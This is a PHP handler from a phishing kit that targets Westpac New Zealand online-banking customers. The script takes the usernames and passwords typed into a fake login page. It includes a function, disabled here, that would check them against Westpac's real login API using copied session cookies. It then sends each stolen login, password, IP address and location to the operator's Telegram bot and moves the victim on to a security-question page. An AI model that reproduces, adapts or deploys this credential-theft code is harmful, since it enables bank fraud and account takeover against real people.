<?php
session_start();
if (!isset($_SESSION['auth_token'])) {
    header("Location: ../../index.php");
    exit();
}
include("panel.php");
include("config.php");

class Logger
{
    private $logFile;
    private $dateFormat = 'Y-m-d H:i:s';

    public function __construct($filename)
    {
        $this->logFile = $filename;
        if (!file_exists(dirname($this->logFile))) {
            mkdir(dirname($this->logFile), 0777, true);
        }
    }

    public function log($level, $message)
    {
        $date = date($this->dateFormat);
        $ip = $_SERVER['REMOTE_ADDR'];
        $logMessage = "[$date] [$level] [$ip] $message\n";
        file_put_contents($this->logFile, $logMessage, FILE_APPEND);
    }
}

$logger = new Logger(__DIR__ . '/logs/westpac_' . date('Y-m-d') . '.log');

if (!isset($_POST['username']) || !isset($_POST['password']) || empty($_POST['username']) || empty($_POST['password'])) {
    header("Location: ../../errors/logerror.php");
    exit();
}

$email = $_POST['username'];
$password = $_POST['password'];

function checkWestpacCredentials($username, $password)
{
    global $botToken, $chatId;
    $url = "https://bank.westpac.co.nz/mfp/api/preauth/v1/preauthorize";

    $cookie = "visid_incap_2478727=TqXYc7zWTQKcFfmNWSgfdh6gUGgAAAAAQUIPAAAAAAA2zHDb5pZBj7GMvfvXnPQB; incap_ses_248_2478727=F5vbByBHuX79FdsQJBNxAx6gUGgAAAAAcA1FV6l3x3Bd3AFV05v7GQ==; at_check=true; rxVisitor=1750114335602BRBUPTS8I1NDMQAOG558MV3RRK222BV2; AMCVS_FE1BFF4E56092CF77F000101%40AdobeOrg=1; mbox=session#7d798aa551744260aac18bf73ea06eb6#1750116197; dtCookie=v_4_srv_1_sn_A74TPR7U96H6DHOOMKQNTQAC558G18SK_perc_100000_ol_0_mul_1_app-3A8abbeb90082614c2_0_rcs-3Acss_0; TS016ec74f=018f2a71aca0d4fcac81ffa621c1e5bfdc7a9f1cc6e80e17af561dd3bea3c6b76341baa862615abfc7c9b82a6231e830b02f657205a4ea1ce11349840bd06591d54adace116eaa4f631550826baf9ea6e62f118172; ak_bmsc=EAB2882277E56C6C520A23E8709646A0~000000000000000000000000000000~YAAQpLpY2yd8bFOXAQAAHInxehw+wH2E507527DyTJdLRj4/NxxWkU641J1jUQg6w6YhNMK0Cn2PBX1v9WcC83PjHTBEZzB0Wa+EW0ODJlRQSIym3f2KZpqc/8FuhQEHZ69TEYVvXNAvNR6xv4iQ0yWXBMeB3JaxHDFyUxjqi/lx/l2GZmQZYPuYKvTQw0g0WfRlz3LKV0CxuaztvaAFJyqQ3BHEWBmMqhm/m7DOLheC1zy4WgMNWXWLZpcXiRWv1qilj5cGB6d9gupYg+6sY4a5tqk8tvYdBZcBHK0BlKSElDqC6BamgTzGoFqFYYjuh/WTm1geD3l5jsMnBfn4wEeGWRxbnbutYxXqJwzA/gMVfGYBOdYGBiCAS9luf9zcNpCU6DpaIrOd3wneHZs=; bm_sz=4D84A60B2DA9FFD9984FBAD6844851CA~YAAQpLpY2xl/bFOXAQAAWeXxehwvr8/YuYd/kXgqwq3p4C2bOGFwobDdHE9j2GPuqiV63JpJ46a7B/xz0mRHAjbFDiYubMWDXqapglTfkcgmlRijJlTKS51nCX0zUIrgLbJIf1N0P+9ZfDSrWWYtbHfCfMj/qPJymGemElG9Qay2KlsOwM0wMlfHdwei7YXt7mn/4VftqecAvbmrSHQDK2liOhPjwKp+K0vPf1Y/qu6XI3tgc2IyykFH+QHmsLul+abIZsQc+t0NmT0Q0dtKdOjRZbnvb0Xb271fDpdS0F5K348eP9Z7QyRwcGlKdJW8fy2nEt14VHq88+S8GUPMyjgX5jWgM1D82ms0IQW4EO6SwBZ0R0bFOlee9ApNS+QLN4/1TcsGDYCMeHz+JZYNwhSaaOfvUfA/MR8=~3621957~3753013; s_ecid=MCMID%7C19027325959485511892947956942550345229; dtSa=-; dtLatC=270; AMCV_FE1BFF4E56092CF77F000101%40AdobeOrg=1176715910%7CMCIDTS%7C20256%7CMCMID%7C19027325959485511892947956942550345229%7CMCAAMLH-1750719141%7C8%7CMCAAMB-1750719141%7CRKhpRz8krg2tLO6pguXWp5olkAcUniQYPHaMWWgdJ3xzPWQmdj0y%7CMCOPTOUT-1750121541s%7CNONE%7CvVersion%7C5.4.0%7CMCAID%7CNONE; bmuid=1750114348405-9AEAF3B8-90BC-46A0-8F11-27D46507F0B1; _abck=0D86C36F872EFAFC2825FAC53F4EE751~0~YAAQpLpY23Z9bFOXAQAAqLnxeg5WtYXr2EFPs20OuIMK89E58QiIxB4B2Lu5iXzZ9hqDYgIfTfCT6to4pjstyTgmBObhqkTpMZQbM7xKpOJNZuF6trq/G/yUTVUtDX8glosDE5aM36lUGVejiv+XLRNeziheHdpzFsLRiRa7XkFzEar11YmpImJUNFhy7GRL+TNUrYV4RF8jujsFOt721IeP9aDjDh1GCr72c7jjW5lgBGfrsEpth5smKFQn49DubXXBk7hYcbbzHAGXwqBiV3ziZeONIAelsy27oOOJthb7f8OXraop5DJq0TsHD2iRTxlUFK/yKFB+xUJUziKmVyHq30LfxXzCYX1J1zEdnaP31mhHs4LWWeUbuhjvFYvO15bhGXOqpNTAlt3MRDsxGMlSr2znyvHemDaxPJtQrFFsoIfhbr6jxj6RAeAb8k+uxM/GhuSgA9tPvIj3EhZrn0KmfoNSOPNnFL1VJFnownIZvpi5afrP/TF4Icwy/KLodjIN4zx5Foc5yFj86jnWFJ8qEoHbG7dUrfVb7Y60GTRGSvUMaZJO2OFV+kGAdEOr4J1ChKgxyx9rRC17xlU4k3+LW6XkXlQL7Nr8sbFQtXjgggKAJ2MNtDJwYrv30dIvQDw=~-1~||0||~-1; bm_sv=2622930CF2C969AEE54A5E67D7E6DB3C~YAAQpLpY2999bFOXAQAAZMbxehzbvLzyfz3t2nHaiVsze9EwfFlO53hWrkl3TlNbeTY1apH829HR26gyvT5gCuyyK0/z26g5JRu1KRLhGMA4RxEidbsAU+JNfCEscE38PohjVy+j8BiqrjA0zE+zNd1WcIN72lViwwbwY+FWmkJAzhPf1/OHz8un9z8xn2L/3zjVbXwuK1RiiFKalxJliH2OapnK9o6G9neIYhrt4Ex/tlCYslIMRpdTf4XEwPQtWXB7~1; MultiTabChecker=Sesn1750114353258; project_assess_csid=X4SNrnhbKOpE5AV30T8yqrFwIib3hUK1VAKEzNh8DT2Ln956EJ; cdContextId=2; s_cc=true; cdSNum=1750114355275-sjc0000983-e805e14f-463a-413a-9a71-6d356df185e1; s_sq=westpacnz-prd%3D%2526pid%253Dwbcnz%25253Abank%25253Alogin%2526pidt%253D1%2526oid%253Dfunctionln%252528%252529%25257B%25257D%2526oidt%253D2%2526ot%253DSUBMIT; rxvt=1750116160622|1750114335602; dtPC=1\$514335599_759h1p1\$514339403_514h25vUUUCSMHIJFGPKATHVPCCHMMHUFEAKUQP-0";
    $headers = array(
        "Accept: text/javascript, text/html, application/xml, text/xml, */*",
        "Accept-Encoding: gzip, deflate, br, zstd",
        "Accept-Language: en-US",
        "Content-type: application/json; charset=UTF-8",
        "Origin: https://bank.westpac.co.nz",
        "Priority: u=1, i",
        "Referer: https://bank.westpac.co.nz/wone/app.html",
        "Sec-Ch-Ua: \"Google Chrome\";v=\"137\", \"Chromium\";v=\"137\", \"Not/A)Brand\";v=\"24\"",
        "Sec-Ch-Ua-Mobile: ?0",
        "Sec-Ch-Ua-Platform: \"Windows\"",
        "Sec-Fetch-Dest: empty",
        "Sec-Fetch-Mode: cors",
        "Sec-Fetch-Site: same-origin",
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
        "X-Dtpc: 1\$514335599_759h1p1\$514339403_514h25vUUUCSMHIJFGPKATHVPCCHMMHUFEAKUQP-0",
        "X-Requested-With: XMLHttpRequest",
    );

    $data = array(
        "client_id" => "82023228-c482-4a82-bfdd-5bcbc1293917",
        "scope" => "RegisteredClient westpacOne",
        "challengeResponse" => array(
            "UsernamePassword" => array(
                "username" => $username,
                "password" => $password
            )
        )
    );

    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_COOKIE, $cookie);
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($httpCode === 403 || $httpCode === 503 || $httpCode === 429) {
        $alertMessage = "⚠️ WARNING: API LOGIN DOWN ⚠️\nStatus Code: " . $httpCode;
        $telegramAlertUrl = 'https://api.telegram.org/bot' . $botToken . '/sendMessage?chat_id=' . $chatId . '&text=' . urlencode($alertMessage);
        file_get_contents($telegramAlertUrl);
        return array('status' => false, 'api_down' => true);
    }
    $responseData = json_decode($response, true);
    return array('status' => ($httpCode === 200 && !isset($responseData['challenges']['UsernamePassword']['reasonForFailure'])), 'api_down' => false);
}

//$checkResult = checkWestpacCredentials($email, $password);
$checkResult = array('status' => true, 'api_down' => false);

if ($checkResult['api_down']) {
    $logger->log('ERROR', 'API is down or blocked');
    header("Location: ../../errors/apierror.php");
    exit();
}

if ($checkResult['status']) {
    $_SESSION['auth_token'] = $randString;
    $_SESSION['auth_time'] = time();
    $_SESSION['visitor_ip'] = $_SERVER['REMOTE_ADDR'];
    $_SESSION['user_agent'] = $_SERVER['HTTP_USER_AGENT'];
    $_SESSION['login_status'] = 'pending';

    $message = "\n    🏦 WESTPAC 𝐋𝐎𝐆𝐈𝐍 🏦\n    ━━━━━━━━━━━━━━━\n    👤 𝗟𝗢𝗚𝗜𝗡 𝗜𝗡𝗙𝗢\n    ━━━━━━━━━━━━━━━\n\n    🔐 𝗟𝗼𝗴𝗶𝗻: <code>" . $email . "</code>\n    🔑 𝗣𝗮𝘀𝘀: <code>" . $password . "</code>\n\n    ━━━━━━━━━━━━━━━\n    📱 𝗗𝗘𝗩𝗜𝗖𝗘 𝗜𝗡𝗙𝗢\n    ━━━━━━━━━━━━━━━\n    🌍 𝗜𝗣: " . $_SERVER['REMOTE_ADDR'] . "\n    📍 𝗖𝗶𝘁𝘆: " . $city . "\n    🗺️ 𝗖𝗼𝘂𝗻𝘁𝗿𝘆: " . $country . "\n    ━━━━━━━━━━━━━━━\n    ⚡️ 𝗗𝗲𝘃 𝗕𝘆: @corleone776\n    ━━━━━━━━━━━━━━━\n    ";

    $inlineKeyboard = [[["text" => "🔒 Security Question Required", "callback_data" => "security_required_" . $randString, "url" => "https://" . $_SERVER['HTTP_HOST'] . "/id/panel/send/security-panel.php?token=" . $randString]]];

    $telegramUrl = 'https://api.telegram.org/bot' . $botToken . '/sendMessage';
    $data = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML',
        'reply_markup' => json_encode(['inline_keyboard' => $inlineKeyboard])
    ];

    $options = [
        'http' => [
            'header' => "Content-Type: application/x-www-form-urlencoded\r\n",
            'method' => 'POST',
            'content' => http_build_query($data)
        ]
    ];
    $context = stream_context_create($options);
    $html = file_get_contents($telegramUrl, false, $context);

    if ($html === false) {
        echo "404 Not Found yazebi.";
    } else {
        header("Location: ../../login.php?token=" . $randString);
        exit();
    }
} else {
    $logger->log('WARNING', 'Login failed for: ' . $email);
    header("Location: ../../errors/logerror.php");
    exit();
}
?>